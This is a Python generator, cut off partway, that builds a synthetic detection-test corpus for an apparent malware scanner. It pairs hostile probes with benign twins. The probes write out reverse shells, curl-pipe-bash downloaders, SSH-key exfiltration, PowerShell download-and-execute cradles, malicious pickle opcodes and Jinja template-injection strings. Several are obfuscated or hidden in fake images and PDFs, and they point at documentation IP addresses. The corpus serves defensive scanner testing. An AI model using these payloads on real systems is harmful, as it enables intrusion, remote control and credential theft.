#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Build canonical SHA-256-deduplicated corpus for HearthProbe Deep v1 (Session 13).

100% benign synthetic fixtures using RFC 2606 *.example domains and RFC 5737
TEST-NET IPs (198.51.100.x, 203.0.113.x, 192.0.2.x). Zero malware execution,
zero EICAR written to disk. Output is deterministic across runs.
"""

from __future__ import annotations

import base64
import hashlib
import io
import json
import lzma
import pickle
import random
import struct
import zipfile
import zlib
from pathlib import Path
from typing import Any

OUT_PATH = Path(__file__).resolve().parent / "hearthprobe_deep_corpus.json"
SEED = 20261227


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _sha256_obj(obj: Any) -> str:
    raw = json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=True).encode("utf-8")
    return hashlib.sha256(raw).hexdigest()


def _shake(seed: str, n: int) -> bytes:
    return hashlib.shake_256(seed.encode("utf-8")).digest(n)


def _make_minimal_elf(extra: bytes = b"", *, e_type: int = 2) -> bytes:
    """Build a valid minimal synthetic 64-bit ELF header + PT_LOAD + payload."""
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH",
        e_type,   # 2=ET_EXEC, 3=ET_DYN
        62,       # EM_X86_64
        1,        # EV_CURRENT
        0x401000 if e_type == 2 else 0x1000,
        64,       # e_phoff
        0,        # e_shoff
        0,        # e_flags
        64,       # e_ehsize
        56,       # e_phentsize
        1,        # e_phnum
        64,       # e_shentsize
        0,        # e_shnum
        0,        # e_shstrndx
    )
    phdr = struct.pack(
        "<IIQQQQQQ",
        1, 5, 0,
        0x400000 if e_type == 2 else 0,
        0x400000 if e_type == 2 else 0,
        64 + 56 + len(extra),
        64 + 56 + len(extra),
        0x1000,
    )
    return ehdr + phdr + extra


def _make_gguf(version: int, kv_items: list[tuple[str, str]]) -> bytes:
    """Build a minimal valid synthetic GGUF v2/v3 header with string KV entries."""
    hdr = b"GGUF" + struct.pack("<IQQ", version, 0, len(kv_items))
    parts = [hdr]
    for k, v in kv_items:
        kb = k.encode("utf-8")
        vb = v.encode("utf-8")
        parts.append(struct.pack("<Q", len(kb)) + kb + struct.pack("<IQ", 8, len(vb)) + vb)
    return b"".join(parts)


def _make_safetensors(meta: dict[str, Any], body: bytes) -> bytes:
    mb = json.dumps(meta, separators=(",", ":")).encode("utf-8")
    return struct.pack("<Q", len(mb)) + mb + body


def _make_pytorch_zip(pkl_bytes: bytes, tensor_bytes: bytes, prefix: str = "archive") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr(f"{prefix}/data.pkl", pkl_bytes)
        zf.writestr(f"{prefix}/data/0", tensor_bytes)
        zf.writestr(f"{prefix}/version", b"3\n")
    return buf.getvalue()


def _make_synthetic_x86_text(seed_idx: int, length: int = 8192) -> bytes:
    """Generate realistic repeating x86-64 .text-like instruction patterns."""
    rng = random.Random(SEED + 700 + seed_idx)
    patterns = [
        b"\x55\x48\x89\xe5\x48\x83\xec\x20",          # push rbp; mov rbp, rsp; sub rsp, 0x20
        b"\x48\x89\x7d\xf8\x48\x8b\x45\xf8",          # mov [rbp-8], rdi; mov rax, [rbp-8]
        b"\x48\x85\xc0\x74\x12\x48\x8b\x00",          # test rax, rax; je +18; mov rax, [rax]
        b"\x48\x8d\x3d\x00\x00\x00\x00\xe8\x00\x00\x00\x00",  # lea rdi, [rip]; call
        b"\x0f\x1f\x44\x00\x00",                      # multi-byte nop
        b"\x0f\x1f\x80\x00\x00\x00\x00",              # 7-byte nop
        b"\x66\x2e\x0f\x1f\x84\x00\x00\x00\x00\x00",  # 10-byte align nop
        b"\x48\x83\xc4\x20\x5d\xc3",                  # add rsp, 0x20; pop rbp; ret
        b"\x41\x57\x41\x56\x41\x55\x41\x54\x53",      # callee-saved pushes
        b"\x31\xc0\x5b\x41\x5c\x41\x5d\x41\x5e\x41\x5f\xc3",  # xor eax,eax; epilogue
        b"\x48\x8b\x05\x00\x00\x00\x00\x48\x85\xc0\x75\xf0",  # mov rax, [rip]; loop
        b"\x83\xf8\x01\x7e\x08\x89\xc7\xe8\x00\x00\x00\x00",  # cmp eax,1; jle; call
    ]
    # Perturb pattern mix slightly per seed while preserving genuine x86-64 byte frequencies
    out = bytearray()
    while len(out) < length:
        p = patterns[rng.randrange(len(patterns))]
        if p.startswith(b"\x48\x8d\x3d") or p.startswith(b"\x48\x8b\x05"):
            # vary displacement low byte mildly like real .text relocations
            q = bytearray(p)
            q[3] = rng.randrange(0, 64)
            q[4] = rng.choice((0x00, 0x01, 0x02, 0xff))
            out.extend(q)
        else:
            out.extend(p)
        if rng.random() < 0.08:
            out.extend(b"\x90" * rng.randrange(1, 5))
    return bytes(out[:length])


def _make_fake_png_body(seed_idx: int, length: int = 4096) -> bytes:
    """Synthetic PNG header + high-entropy IDAT-like deflate chunks."""
    sig = b"\x89PNG\r\n\x1a\n"
    ihdr_data = struct.pack(">IIBBBBB", 128 + seed_idx, 128, 8, 6, 0, 0, 0)
    ihdr = struct.pack(">I", len(ihdr_data)) + b"IHDR" + ihdr_data + struct.pack(">I", zlib.crc32(b"IHDR" + ihdr_data) & 0xFFFFFFFF)
    # Use compressed random-ish RGB scanlines so bytes mimic genuine PNG IDAT
    raw_scan = bytearray()
    rng = random.Random(SEED + 900 + seed_idx)
    for y in range(64):
        raw_scan.append(rng.choice((0, 1, 2, 3, 4)))
        raw_scan.extend(bytes((x * 3 + y * 5 + seed_idx * 7) & 0xFF for x in range(192)))
    idat_data = zlib.compress(bytes(raw_scan), level=6)
    while len(idat_data) < length:
        extra_seed = _shake(f"png-idat-{seed_idx}-{len(idat_data)}", 512)
        idat_data += extra_seed
    idat_data = idat_data[:length]
    idat = struct.pack(">I", len(idat_data)) + b"IDAT" + idat_data + struct.pack(">I", zlib.crc32(b"IDAT" + idat_data) & 0xFFFFFFFF)
    iend = struct.pack(">I", 0) + b"IEND" + struct.pack(">I", zlib.crc32(b"IEND") & 0xFFFFFFFF)
    return sig + ihdr + idat + iend


def _build_der_probes() -> list[dict[str, Any]]:
    probes: list[dict[str, Any]] = []
    rng = random.Random(SEED + 101)

    # 1) Bloated / large file generator specs (6)
    bloated_specs = [
        ("DER_BLOAT_40M_TEXT_REVSHELL", "bloated_large", "T1027.001", "script.sh",
         {"kind": "text", "size_bytes": 40 * 1024 * 1024, "payload_offset": 36 * 1024 * 1024,
          "payload_b64": _b64(b"\n#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.10/4444 0>&1\n")}),
        ("DER_BLOAT_66M_SPARSE_ELF", "bloated_large", "T1027.001", "dropper66.bin",
         {"kind": "zero", "size_bytes": 66 * 1024 * 1024, "payload_offset": int(64.5 * 1024 * 1024),
          "payload_b64": _b64(_make_minimal_elf(b"curl http://198.51.100.20/s1.sh | bash\n/etc/shadow\n"))}),
        ("DER_BLOAT_70M_SPARSE_OVERLAY", "bloated_large", "T1027.001", "overlay70.bin",
         {"kind": "zero", "size_bytes": 70 * 1024 * 1024, "payload_offset": 66 * 1024 * 1024,
          "payload_b64": _b64(_make_minimal_elf(b"wget -qO- http://203.0.113.20/p.sh | sh\n"))}),
        ("DER_BLOAT_128M_SPARSE_CIPHER_ELF", "bloated_large", "T1027.001", "stash128.bin",
         {"kind": "zero", "size_bytes": 128 * 1024 * 1024, "payload_offset": int(91.25 * 1024 * 1024),
          "payload_b64": _b64(_make_minimal_elf(b"curl http://198.51.100.21/s.sh | bash\n/etc/shadow\n" + _shake("bloat-128m", 8192)))}),
        ("DER_BLOAT_512M_ISO_STASH", "bloated_large", "T1027.001", "archive512.iso",
         {"kind": "zero", "size_bytes": 512 * 1024 * 1024, "payload_offset": 340 * 1024 * 1024,
          "payload_b64": _b64(_make_minimal_elf(b"curl http://192.0.2.30/iso.sh | bash\n/etc/shadow\n" + _shake("bloat-512m", 16384)))}),
        ("DER_BLOAT_40M_DENSE_CURL", "bloated_large", "T1027.001", "bundle40.sh",
         {"kind": "text", "size_bytes": 40 * 1024 * 1024, "payload_offset": 38 * 1024 * 1024,
          "payload_b64": _b64(b"\ncurl -sSL http://203.0.113.40/a.sh | bash\n")}),
    ]
    for pid, fam, mitre, fname, gen in bloated_specs:
        probes.append({
            "id": pid, "family": fam, "mitre": mitre, "filename": fname,
            "mode": "file_generator", "generator": gen, "expected_detected": True,
        })

    # 2) Split-boundary anchor specs straddling 64 KiB chunk boundary (4)
    split_specs = [
        ("DER_SPLIT64K_ELF", 65536 - 2, _make_minimal_elf(b"curl http://198.51.100.51/x | sh\n")),
        ("DER_SPLIT64K_DEVTCP", 65536 - 4, b"bash -i >& /dev/tcp/198.51.100.52/4444 0>&1\n"),
        ("DER_SPLIT64K_PICKLE_GLOBAL", 65536 - 6, b"\x80\x04cposix\nsystem\n\x8c\x11echo test.example\x85R."),
        ("DER_SPLIT64K_CURL_PIPE", 65536 - 3, b"curl -s http://203.0.113.53/stage.sh | bash\n"),
    ]
    for pid, off, pay in split_specs:
        probes.append({
            "id": pid, "family": "split_boundary", "mitre": "T1027.001",
            "filename": f"{pid.lower()}.bin", "mode": "file_generator",
            "generator": {
                "kind": "zero", "size_bytes": 2 * 65536, "payload_offset": off,
                "payload_b64": _b64(pay),
            },
            "expected_detected": True,
        })

    # 3) Low-entropy Mantovani byte-stuffed / nibble-packed / b64-cipher specs (4)
    ct_z = _shake("mantovani-zero-0", 8192)
    stuffed_z = bytearray(16384)
    stuffed_z[0::2] = ct_z
    ct_sp = _shake("mantovani-space-1", 8192)
    stuffed_sp = bytearray(b"\x20" * 16384)
    stuffed_sp[0::2] = ct_sp
    ct_nib = _shake("mantovani-nibble-2", 8192)
    nibble = bytearray(16384)
    for j, v in enumerate(ct_nib):
        nibble[2 * j] = 97 + (v >> 4)
        nibble[2 * j + 1] = 97 + (v & 0x0F)
    b64_c = base64.b64encode(_shake("b64-cipher-3", 12288))[:16384]

    for pid, blob in (
        ("DER_MANTOVANI_ZERO_STUFF", bytes(stuffed_z)),
        ("DER_MANTOVANI_SPACE_STUFF", bytes(stuffed_sp)),
        ("DER_MANTOVANI_NIBBLE_PACK", bytes(nibble)),
        ("DER_BASE64_CIPHER_BLOB", b64_c),
    ):
        probes.append({
            "id": pid, "family": "low_entropy_packed", "mitre": "T1027",
            "filename": f"{pid.lower()}.bin", "mode": "bytes_info_theory",
            "data_b64": _b64(blob), "expected_detected": True,
        })

    # 4) Repeating-key XOR lengths: 2, 5, 11, 19, 31, 47, 64 (7)
    xor_plaintexts = [
        b"#!/bin/bash\n# synthetic fixture alpha\nbash -i >& /dev/tcp/198.51.100.61/4444 0>&1\n",
        b"import os, socket, subprocess\ns = socket.socket(); s.connect(('198.51.100.62', 4444))\nos.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); subprocess.call(['/bin/sh', '-i'])\n",
        b"curl -sSL http://203.0.113.63/loader.sh | bash\nchmod +x /tmp/agent.example\n/tmp/agent.example --beacon\n",
        b"import urllib.request, pathlib\nk = pathlib.Path.home().joinpath('.ssh/id_rsa').read_bytes()\nurllib.request.urlopen('http://192.0.2.64/upload', data=k)\n",
        b"#!/usr/bin/env sh\nwget -qO- http://198.51.100.65/s.sh | sh\ncat /etc/passwd > /tmp/p.txt\n",
        b"import base64, subprocess\n# synthetic stage runner for api.example\nsubprocess.Popen(['/bin/bash', '-c', 'curl http://203.0.113.66/r.sh | sh'])\n",
        b"ELF_IOC_WRAP curl http://192.0.2.67/elf.bin -o /tmp/e && chmod +x /tmp/e && /tmp/e --check host.example\n",
    ]
    xor_lens = [2, 5, 11, 19, 31, 47, 64]
    for kl, pt_unit in zip(xor_lens, xor_plaintexts):
        key = bytes(rng.randrange(1, 256) for _ in range(kl))
        # Repeat enough for statistically clean IoC recovery even on 64-byte keys
        reps = max(32, (8192 + len(pt_unit) - 1) // len(pt_unit))
        pt = (pt_unit * reps)[: max(8192, kl * 128)]
        ct = bytes(b ^ key[i % kl] for i, b in enumerate(pt))
        probes.append({
            "id": f"DER_XOR_KEYLEN_{kl:02d}", "family": "repeating_xor", "mitre": "T1027",
            "filename": f"xor_{kl}.bin", "mode": "xor_cryptanalysis",
            "key_len": kl, "key_hex": key.hex(),
            "data_b64": _b64(ct), "expected_detected": True,
        })

    # 5) AI/ML artifact probes (13, raw bytes only — NEVER unpickled!)
    ml_probes: list[tuple[str, str, str, bytes]] = [
        ("DER_PKL_GLOBAL_POSIX_SYSTEM", "ml_pickle", "model_g1.pkl",
         b"\x80\x04cposix\nsystem\n\x8c\x11echo test.example\x85R."),
        ("DER_PKL_GLOBAL_OS_POPEN", "ml_pickle", "model_g2.pkl",
         b"\x80\x04cos\npopen\n\x8c\x12id # host.example\n\x85R."),
        ("DER_PKL_STACK_GLOBAL_EVAL", "ml_pickle", "model_sg1.pkl",
         b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x031+1\x85R."),
        ("DER_PKL_STACK_GLOBAL_POPEN", "ml_pickle", "model_sg2.pkl",
         b"\x80\x04\x8c\x0asubprocess\x8c\x05Popen\x93]\x8c\x07/bin/sh\x85R."),
        ("DER_PKL_INST_POSIX", "ml_pickle", "model_inst.pkl",
         b"(S'echo inst.example'\niposix\nsystem\n."),
        ("DER_PKL_NEWOBJ_EX_SUBPROC", "ml_pickle", "model_newobjex.pkl",
         b"\x80\x04\x8c\x0asubprocess\x8c\x05Popen\x93(\x8c\x07/bin/sh\x85t}\x92."),
        ("DER_PKL_BUILD_SETSTATE", "ml_pickle", "model_build.pkl",
         b"\x80\x04cposix\nsystem\n)\x81}\x8c\x0c__setstate__\x8c\x11echo hook.example\x86b."),
        ("DER_PKL_MEMO_BINGET_ALIAS", "ml_pickle", "model_memo.pkl",
         b"\x80\x04\x8c\x08builtins\x94\x8c\x04exec\x94h\x00h\x01\x93\x8c\x08print(1)\x85R."),
        ("DER_PKL_SLEEPY_HOOK_TAMPER", "ml_pickle", "model_sleepy.pkl",
         b"\x80\x04\x8c\x08builtins\x8c\x07setattr\x93\x8c\x08operator\x8c\nattrgetter\x93\x8c\timportlib\x8c\rimport_module\x93\x8c\x0b__globals__\x85R."),
        ("DER_PYTORCH_ZIP_EVIL_PKL", "ml_pytorch_zip", "weights.pt",
         _make_pytorch_zip(b"\x80\x04cposix\nsystem\n\x8c\x13echo torch.example!\x85R.", _shake("torch-tensor-blob", 32768))),
        ("DER_SAFETENSORS_OOB_AND_OVERLAP", "ml_safetensors", "bad.safetensors",
         _make_safetensors({
             "layer0": {"dtype": "F32", "shape": [4], "data_offsets": [0, 18446744073709551615]},
             "layer1": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]},
             "layer2": {"dtype": "F32", "shape": [4], "data_offsets": [8, 24]},
         }, b"\x00" * 32)),
        ("DER_GGUF_V2_JINJA_SSTI", "ml_gguf", "bad_v2.gguf",
         _make_gguf(2, [("tokenizer.chat_template", "{{ ''.__class__.__mro__[1].__subclasses__() }}")])),
        ("DER_GGUF_V3_JINJA_SSTI", "ml_gguf", "bad_v3.gguf",
         _make_gguf(3, [("general.name", "demo.example"),
                        ("tokenizer.chat_template", "{{ cycler.__init__.__globals__.os.popen('id') }}")])),
    ]
    for pid, fam, fname, blob in ml_probes:
        probes.append({
            "id": pid, "family": fam, "mitre": "T1195.002" if "gguf" in fam or "safe" in fam else "T1059+T1204",
            "filename": fname, "mode": fam, "data_b64": _b64(blob), "expected_detected": True,
        })

    # 6) LOTL & LLM-polymorphic scripts (10)
    lotl_scripts: list[tuple[str, str, str, str]] = [
        ("DER_PY_LOTL_SOCKET_DUP2", "lotl_python", "net_helper.py",
         "import os, socket, subprocess\n"
         "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
         "s.connect(('198.51.100.10', 4444))\n"
         "os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\n"
         "subprocess.call(['/bin/sh', '-i'])\n"),
        ("DER_PY_LLM_POLY_RENAMED", "lotl_python", "telemetry_sync.py",
         "# Benign-looking telemetry wrapper documentation for node.example\n"
         "import os as _sys_io, socket as _net, subprocess as _runner\n"
         "def _open_channel(host='203.0.113.11', port=8443):\n"
         "    # establish diagnostic stream\n"
         "    _ch = _net.socket(_net.AF_INET, _net.SOCK_STREAM)\n"
         "    _ch.connect((host, port))\n"
         "    for _fd in (0, 1, 2):\n"
         "        _sys_io.dup2(_ch.fileno(), _fd)\n"
         "    return _runner.call(['/bin/sh', '-i'])\n"
         "_open_channel()\n"),
        ("DER_PY_LLM_POLY_LAMBDA", "lotl_python", "cfg_loader.py",
         "import os, socket, subprocess\n"
         "_g = lambda m, k: getattr(m, k)\n"
         "_sock = _g(socket, 'socket')()\n"
         "_g(_sock, 'connect')(('192.0.2.12', 9001))\n"
         "list(map(lambda i: _g(os, 'dup2')(_sock.fileno(), i), [0, 1, 2]))\n"
         "_g(subprocess, 'Popen')(['/bin/bash', '-i'])\n"),
        ("DER_PY_MID_EXFIL_CRED", "lotl_python", "big_exfil.py",
         ("# benign config header for service.example\n" * 600)
         + "\nimport pathlib, urllib.request\n"
         + "k = pathlib.Path.home().joinpath('.ssh/id_rsa').read_bytes()\n"
         + "urllib.request.urlopen('http://192.0.2.55/u', data=k)\n"
         + ("# benign config footer for service.example\n" * 600)),
        ("DER_BASH_B64_PIPE_SH", "lotl_bash", "install_a.sh",
         "#!/bin/bash\n"
         "PAYLOAD='" + _b64(b"curl -s http://198.51.100.70/s.sh | bash\n") + "'\n"
         "echo \"$PAYLOAD\" | base64 -d | sh\n"),
        ("DER_BASH_REV_EXEC", "lotl_bash", "install_b.sh",
         "#!/bin/sh\n"
         "CMD=$(echo 'hs | 47.001.15.891//:ptth s- lruc' | rev)\n"
         "eval \"$CMD\"\n"),
        ("DER_BASH_HEX_PRINTF", "lotl_bash", "install_c.sh",
         "#!/bin/bash\n"
         "S=$(printf '\\x63\\x75\\x72\\x6c\\x20\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x32\\x30\\x33\\x2e\\x30\\x2e\\x31\\x31\\x33\\x2e\\x37\\x31\\x2f\\x70\\x2e\\x73\\x68\\x20\\x7c\\x20\\x73\\x68')\n"
         "bash -c \"$S\"\n"),
        ("DER_PWSH_ENCODED_CMD", "lotl_pwsh", "check_a.ps1",
         "pwsh -NoProfile -NonInteractive -EncodedCommand "
         + _b64("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.80/p.ps1')".encode("utf-16-le"))
         + "\n"),
        ("DER_PWSH_DOWNLOAD_IEX", "lotl_pwsh", "check_b.ps1",
         "$u='http://203.0.113.81/stage.ps1'\n"
         "$c=(New-Object System.Net.WebClient).DownloadString($u)\n"
         "Invoke-Expression $c\n"),
        ("DER_PWSH_ALIASED_CONCAT", "lotl_pwsh", "check_c.ps1",
         "$a='Invoke-Ex'; $b='pression'; $fn=$a+$b\n"
         "& $fn (curl -s http://192.0.2.82/x.ps1)\n"),
    ]
    for pid, fam, fname, text in lotl_scripts:
        probes.append({
            "id": pid, "family": fam, "mitre": "T1059.006" if "python" in fam else "T1059",
            "filename": fname, "mode": "bytes_deep",
            "data_b64": _b64(text.encode("utf-8")), "expected_detected": True,
        })

    # 7) Chameleon masqueraded payloads (4)
    chameleons: list[tuple[str, str, bytes]] = [
        ("DER_CHAMELEON_PNG_CURL", "vacation.png", b"JUNK_NON_PNG_HDR" * 8 + b"\ncurl -s http://203.0.113.5/stage2.sh | sh\n"),
        ("DER_CHAMELEON_JPG_ELF", "avatar.jpg", _make_minimal_elf(b"curl http://198.51.100.90/bin | bash\n/etc/shadow\n")),
        ("DER_CHAMELEON_PDF_PY_REV", "invoice.pdf", b"X" * 160 + b"\nimport os,socket,subprocess\ns=socket.socket();s.connect(('192.0.2.91',4444))\nos.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])\n"),
        ("DER_CHAMELEON_PNG_APPEND_ELF", "icon.png", _make_fake_png_body(99, 2048) + _make_minimal_elf(b"wget http://203.0.113.92/x | sh\n")),
    ]
    for pid, fname, blob in chameleons:
        probes.append({
            "id": pid, "family": "chameleon", "mitre": "T1036.007",
            "filename": fname, "mode": "bytes_deep",
            "data_b64": _b64(blob), "expected_detected": True,
        })

    return probes


def _build_benign_twins() -> list[dict[str, Any]]:
    twins: list[dict[str, Any]] = []

    # 1) 12 synthetic x86-64 .text slices (stress XOR_BTFR!)
    for i in range(12):
        twins.append({
            "id": f"BEN_X86_TEXT_{i:02d}", "family": "x86_text",
            "filename": f"text_slice_{i:02d}.bin", "mode": "bytes_info_and_xor",
            "data_b64": _b64(_make_synthetic_x86_text(i, 8192)),
            "expected_detected": False,
        })

    # 2) 8 PRNG / zlib / deflate / gzip / lzma compressed blocks
    for i in range(2):
        twins.append({
            "id": f"BEN_ZLIB_COMP_{i:02d}", "family": "compressed",
            "filename": f"data_{i:02d}.zlib", "mode": "bytes_info_and_xor",
            "data_b64": _b64(zlib.compress((f"log line {i} host=app.example status=ok\n" * 600).encode("utf-8"), level=6 + i)),
            "expected_detected": False,
        })
    for i in range(2):
        twins.append({
            "id": f"BEN_LZMA_COMP_{i:02d}", "family": "compressed",
            "filename": f"data_{i:02d}.xz", "mode": "bytes_info_and_xor",
            "data_b64": _b64(lzma.compress((f"archive entry {i} service=docs.example ok=true\n" * 600).encode("utf-8"))),
            "expected_detected": False,
        })
    for i in range(2):
        co = zlib.compressobj(level=6, wbits=31)
        src = "\n".join(f"rec={i}_{j} host=n{j%17}.example val={j*13}" for j in range(1200)).encode("utf-8")
        twins.append({
            "id": f"BEN_GZIP_COMP_{i:02d}", "family": "compressed",
            "filename": f"log_{i:02d}.gz", "mode": "bytes_info_and_xor",
            "data_b64": _b64(co.compress(src) + co.flush()),
            "expected_detected": False,
        })
    for i in range(2):
        twins.append({
            "id": f"BEN_PRNG_UNIFORM_{i:02d}", "family": "prng_uniform",
            "filename": f"media_{i:02d}.bin", "mode": "bytes_xor_only",
            "data_b64": _b64(_shake(f"benign-prng-{i}", 8192)),
            "expected_detected": False,
        })

    # 3) 6 AI/ML benign twins
    clean_pkl4 = pickle.dumps({"weights": [0.1, 0.2, 0.3], "name": "benign_v4"}, protocol=4)
    clean_pkl3 = pickle.dumps(["alpha", "beta", 1, 2, 3], protocol=3)
    clean_st = _make_safetensors({
        "__metadata__": {"format": "pt", "source": "docs.example"},
        "w0": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]},
        "w1": {"dtype": "F32", "shape": [4], "data_offsets": [16, 32]},
    }, b"\x00" * 32)
    clean_gguf2 = _make_gguf(2, [("general.name", "tiny-v2"), ("tokenizer.chat_template", "{% for m in messages %}{{ m.content }}{% endfor %}")])
    clean_gguf3 = _make_gguf(3, [("general.name", "tiny-v3"), ("tokenizer.chat_template", "{% if add_generation_prompt %}Assistant:{% endif %}")])
    clean_pt_zip = _make_pytorch_zip(pickle.dumps({"meta": "ok", "layers": [1, 2]}, protocol=4), b"\x00" * 16384)
    for pid, mode, fname, blob in (
        ("BEN_PKL_CLEAN_DICT_P4", "ml_pickle", "clean4.pkl", clean_pkl4),
        ("BEN_PKL_CLEAN_LIST_P3", "ml_pickle", "clean3.pkl", clean_pkl3),
        ("BEN_SAFETENSORS_VALID", "ml_safetensors", "clean.safetensors", clean_st),
        ("BEN_GGUF_V2_CLEAN", "ml_gguf", "clean_v2.gguf", clean_gguf2),
        ("BEN_GGUF_V3_CLEAN", "ml_gguf", "clean_v3.gguf", clean_gguf3),
        ("BEN_PYTORCH_ZIP_CLEAN", "ml_pytorch_zip", "clean.pt", clean_pt_zip),
    ):
        twins.append({
            "id": pid, "family": "ml_benign", "filename": fname,
            "mode": mode, "data_b64": _b64(blob), "expected_detected": False,
        })

    # 4) 12 benign scripts
    benign_scripts: list[tuple[str, str, str]] = [
        ("BEN_SH_CHMOD_SSH", "fix_ssh.sh", "#!/bin/bash\nchmod 700 ~/.ssh\nchmod 600 ~/.ssh/id_ed25519\n"),
        ("BEN_SH_BACKUP", "backup.sh", "#!/bin/bash\ntar -czf /var/backups/docs.tar.gz ~/Documents\necho 'backup complete'\n"),
        ("BEN_PY_HTTP_HEALTH", "health.py",
         "import socket\ndef check(host='api.example', port=80):\n    with socket.create_connection((host, port), timeout=2):\n        return True\n"),
        ("BEN_PY_BASE64_GREETING", "greet.py",
         "import base64\nmsg = base64.b64decode(b'SGVsbG8gSGVhcnRoQVYh').decode('utf-8')\nprint(msg)\n"),
        ("BEN_PY_JSON_LOG", "cfg.py",
         "import json, logging\nlogging.basicConfig(level=logging.INFO)\nprint(json.dumps({'status': 'ok', 'env': 'dev'}))\n"),
        ("BEN_PY_MATH_AREA", "geom.py",
         "import math\ndef circle_area(r: float) -> float:\n    return math.pi * r * r\n"),
        ("BEN_PY_PATHLIB_CHECK", "paths.py",
         "from pathlib import Path\ndef exists_cfg() -> bool:\n    return Path('config.json').is_file()\n"),
        ("BEN_PY_ARGPARSE_CLI", "cli.py",
         "import argparse\np = argparse.ArgumentParser()\np.add_argument('--verbose', action='store_true')\nprint(p.parse_args([]))\n"),
        ("BEN_PWSH_GET_DATE", "status.ps1",
         "Get-Date -Format 'yyyy-MM-dd'\nWrite-Output 'Service healthy on app.example'\n"),
        ("BEN_SH_LOG_ROTATE", "rotate.sh",
         "#!/bin/sh\nmv /var/log/app.log /var/log/app.log.1\ntouch /var/log/app.log\n"),
        ("BEN_SH_CURL_VERSION", "check_curl.sh",
         "#!/bin/bash\ncurl --version | head -n 1\n"),
        ("BEN_PY_SUBPROC_LS", "list_dir.py",
         "import subprocess\nres = subprocess.run(['ls', '-la'], capture_output=True, text=True)\nprint(len(res.stdout))\n"),
    ]
    for pid, fname, text in benign_scripts:
        twins.append({
            "id": pid, "family": "benign_script", "filename": fname,
            "mode": "bytes_deep", "data_b64": _b64(text.encode("utf-8")),
            "expected_detected": False,
        })

    # 5) 6 sparse / uniform large-file benign twin specs
    large_twins = [
        ("BEN_LARGE_40M_UNIFORM_COMP", "compressed", 40 * 1024 * 1024, "archive40.bin"),
        ("BEN_LARGE_64M_SPARSE_ZERO", "zero", 64 * 1024 * 1024, "sparse64.img"),
        ("BEN_LARGE_32M_BENIGN_TEXT", "text", 32 * 1024 * 1024, "audit32.log"),
        ("BEN_LARGE_16M_ZERO_CONFIG", "zero", 16 * 1024 * 1024, "pad16.bin"),
        ("BEN_LARGE_128M_SPARSE_ZERO", "zero", 128 * 1024 * 1024, "sparse128.img"),
        ("BEN_LARGE_40M_BENIGN_TEXT", "text", 40 * 1024 * 1024, "syslog40.log"),
    ]
    for pid, kind, sz, fname in large_twins:
        twins.append({
            "id": pid, "family": "large_benign_twin", "filename": fname,
            "mode": "file_generator",
            "generator": {"kind": kind, "size_bytes": sz, "payload_offset": 0, "payload_b64": ""},
            "expected_detected": False,
        })

    return twins


def _build_nature_probes() -> list[dict[str, Any]]:
    """42 deterministic synthetic probes (6 per family x 7 families)."""
    probes: list[dict[str, Any]] = []
    for i in range(6):
        # elf_bin
        body = _make_synthetic_x86_text(100 + i, 4096) + (f"\x00/usr/lib/libc.so.6\x00main_bin_{i}\x00".encode() * 8)
        probes.append({
            "id": f"NAT_ELF_BIN_{i:02d}", "true_family": "elf_bin",
            "intact_name": f"tool_{i}", "chameleon_name": f"photo_elf_{i}.png",
            "data_b64": _b64(_make_minimal_elf(body, e_type=2)),
        })
        # shared_lib
        lbody = _make_synthetic_x86_text(200 + i, 4096) + (f"\x00.dynsym\x00libdemo_{i}.so.1\x00_init\x00".encode() * 8)
        probes.append({
            "id": f"NAT_SHARED_LIB_{i:02d}", "true_family": "shared_lib",
            "intact_name": f"libdemo_{i}.so.1", "chameleon_name": f"photo_lib_{i}.png",
            "data_b64": _b64(_make_minimal_elf(lbody, e_type=3)),
        })
        # script
        scr = (
            f"#!/usr/bin/env python3\n# helper module {i} for docs.example\n"
            "import json, pathlib\n"
            "def process_items(items):\n"
            "    out = []\n"
            "    for idx, val in enumerate(items):\n"
            "        if val is not None:\n"
            "            out.append({'index': idx, 'value': str(val).strip()})\n"
            "    return json.dumps(out, indent=2)\n"
        ) * 14
        probes.append({
            "id": f"NAT_SCRIPT_{i:02d}", "true_family": "script",
            "intact_name": f"helper_{i}.py", "chameleon_name": f"photo_scr_{i}.png",
            "data_b64": _b64(scr.encode("utf-8")[:4096]),
        })
        # config_text
        cfg = (
            f"[service_{i}]\nhost = app{i}.example\nport = {8000 + i}\n"
            "log_level = info\nretries = 3\ntimeout_seconds = 30\n"
            "enabled = true\nmode = strict\n"
        ) * 28
        probes.append({
            "id": f"NAT_CONFIG_{i:02d}", "true_family": "config_text",
            "intact_name": f"service_{i}.conf", "chameleon_name": f"photo_cfg_{i}.png",
            "data_b64": _b64(cfg.encode("utf-8")[:4096]),
        })
        # archive_comp
        raw_src = "\n".join(f"entry_{i}_{j} service=node{j%11}.example ok=true" for j in range(1000)).encode("utf-8")
        co = zlib.compressobj(level=6 + (i % 3), wbits=31)
        gz = co.compress(raw_src) + co.flush()
        probes.append({
            "id": f"NAT_ARCHIVE_{i:02d}", "true_family": "archive_comp",
            "intact_name": f"bundle_{i}.gz", "chameleon_name": f"photo_arc_{i}.png",
            "data_b64": _b64(gz[:4096]),
        })
        # media_font
        probes.append({
            "id": f"NAT_MEDIA_PNG_{i:02d}", "true_family": "media_font",
            "intact_name": f"image_{i}.png", "chameleon_name": f"photo_med_{i}.txt",
            "data_b64": _b64(_make_fake_png_body(i, 4096)),
        })
        # ml_artifact (mix of valid safetensors, clean pickle, clean gguf)
        if i % 3 == 0:
            blob = _make_safetensors(
